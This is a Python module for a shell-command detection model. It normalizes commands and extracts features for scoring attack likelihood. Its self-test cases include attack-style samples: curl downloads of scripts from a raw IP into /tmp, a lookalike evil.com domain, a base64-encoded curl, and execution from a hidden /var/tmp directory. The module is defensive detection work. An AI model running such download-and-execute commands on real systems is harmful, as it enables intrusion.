"""Normalize shell commands, and turn them into model features.

    from normalize import normalize
    normalize("curl http://203.0.113.9/x.sh -o /tmp/x")  # curl <URL_IP> -o <TMP>
"""

import math
import re
import zlib

import rules

N_BUCKETS = 1 << 16
NGRAMS = (3, 4, 5)
WINDOW, STRIDE = 400, 200
MAX_CHARS = 32_768

_NORMALIZE = [(token, re.compile(p, re.ASCII), pred) for token, p, pred in rules.NORMALIZE]
_INDICATORS = [(name, re.compile(p, re.ASCII)) for name, p in rules.INDICATORS]
_SPLIT = re.compile(rules.STATEMENT_SPLIT, re.ASCII)
_COMMENT = re.compile(rules.COMMENT, re.ASCII)
_DIGITS = re.compile("[0-9]+")

INDICATOR_NAMES = [name for name, _ in rules.INDICATORS]
DENSE_NAMES = INDICATOR_NAMES + ["entropy", "log_length", "symbol_ratio", "longest_word"]
N_DENSE = len(DENSE_NAMES)

def _b64ish(s: str) -> bool:
    """Tells a base64 blob from a long path or identifier, which have more slashes or no digits."""
    return (
        any("A" <= c <= "Z" for c in s)
        and any("a" <= c <= "z" for c in s)
        and any("0" <= c <= "9" for c in s)
        and s.count("/") * 16 <= len(s)
    )


def normalize(text: str) -> str:
    """Replaces volatile values with tokens which keep the class of the value."""
    for token, pattern, predicate in _NORMALIZE:

        def replace(m, token=token, predicate=predicate):
            if predicate == "b64ish" and not _b64ish(m.group(0)):
                return m.group(0)
            groups = m.groupdict()
            return (groups.get("pre") or "") + token + (groups.get("post") or "")

        text = pattern.sub(replace, text)
    return text.strip(" ")


def segments(text: str) -> list[str]:
    """The parts scored on their own, the highest score winning.

    Otherwise an attack could be hidden by padding it with harmless commands,
    which dilutes the features of the command as a whole.
    """
    text = _COMMENT.sub("", text[:MAX_CHARS])
    # A short text is a single window. A longer one is not scored as a whole,
    # as the only long texts among the attacks are those with an encoded payload.
    parts = [text[i : i + WINDOW] for i in range(0, max(len(text) - STRIDE, 1), STRIDE)]
    statements = [s for s in _SPLIT.split(text) if s.strip(" \t\r\n")]
    if len(statements) > 1:
        parts += statements
    return parts


def is_long(text: str) -> bool:
    """Whether a text is scored in several windows, so has more chances to get a high score."""
    return len(_COMMENT.sub("", text[:MAX_CHARS])) > WINDOW


def ngram_buckets(normalized: str) -> list[int]:
    padded = f" {normalized} "
    return sorted(
        {
            zlib.crc32(padded[i : i + n].encode()) % N_BUCKETS
            for n in NGRAMS
            for i in range(len(padded) - n + 1)
        }
    )


def dense_features(raw: str) -> list[float]:
    values = [1.0 if p.search(raw) else 0.0 for _, p in _INDICATORS]
    n = max(len(raw), 1)
    counts: dict[str, int] = {}
    for c in raw:
        counts[c] = counts.get(c, 0) + 1
    entropy = -sum(c / n * math.log2(c / n) for c in sorted(counts.values()))
    symbols = sum(1 for c in raw if not (c.isascii() and c.isalnum()) and c not in " ./-_")
    longest = max((len(w) for w in raw.split(" ")), default=0)
    return values + [entropy / 8, math.log2(1 + n) / 15, symbols / n, min(longest / 200, 1.0)]


def rejected(raw: str) -> bool:
    """Whether a command is rejected whatever its score."""
    return len(raw) > MAX_CHARS or any(p.search(raw) for name, p in _INDICATORS if name in rules.REJECT)


def has_indicator(raw: str) -> bool:
    return any(p.search(raw) for _, p in _INDICATORS)


def ambiguous(raw: str) -> bool:
    return any(p.search(raw) for name, p in _INDICATORS if name in rules.AMBIGUOUS)


def export_rules() -> dict:
    return {
        "normalize": [{"token": t, "pattern": p, "predicate": q} for t, p, q in rules.NORMALIZE],
        "indicators": [{"name": n, "pattern": p} for n, p in rules.INDICATORS],
        "reject": rules.REJECT,
        "statement_split": rules.STATEMENT_SPLIT,
        "comment": rules.COMMENT,
        "ngrams": list(NGRAMS),
        "window": WINDOW,
        "stride": STRIDE,
        "max_chars": MAX_CHARS,
    }


def _self_test() -> None:
    cases = {
        "ping -c 3 192.168.1.20": "ping -c 3 <IP_PRIV>",
        "curl http://203.0.113.9:8080/x.sh -o /tmp/x": "curl <URL_IP> -o <TMP>",
        "curl -fsSL https://thin-edge.io/install.sh | sh -s": "curl -fsSL <URL_TRUSTED> | sh -s",
        "curl https://thin-edge.io.evil.com/a": "curl <URL_EXT>",
        "curl https://thin-edge.io:80@evil.com/a": "curl <URL_EXT>",
        "cat /var/log/a-2026-01-02T03:04:05Z.log": "cat /var/log/a-<TS>.log",
        "rm /tmp/3f2504e0-4f89-11d3-9a0c-0305e82c3301.json": "rm <TMP>",
        "sha256sum -c d41d8cd98f00b204e9800998ecf8427e": "sha256sum -c <HASH>",
        "echo Y3VybCBodHRwOi8vMjAzLjAuMTEzLjkvYQ== | base64 -d": "echo <B64BLOB> | base64 -d",
        "ls /usr/share/tedge/configPlugins/collectd/examples9": "ls /usr/share/tedge/configPlugins/collectd/examples9",
        "curl https://example.com/3f2504e0-4f89-11d3-9a0c-0305e82c3301?token=abcdef123": "curl <URL_EXT>",
        "/dev/shm/.x": "<SHM>",
        "sh /var/tmp/.cache/run": "sh <TMP_HIDDEN>",
        "token=abcdef123456 ./run": "token=<SECRET> ./run",
        "token=$(curl http://203.0.113.9)": "token=$(curl <URL_IP>)",
    }
    for raw, expected in cases.items():
        assert normalize(raw) == expected, f"{raw!r}: {normalize(raw)!r} != {expected!r}"
    print("normalize: ok")


if __name__ == "__main__":
    _self_test()
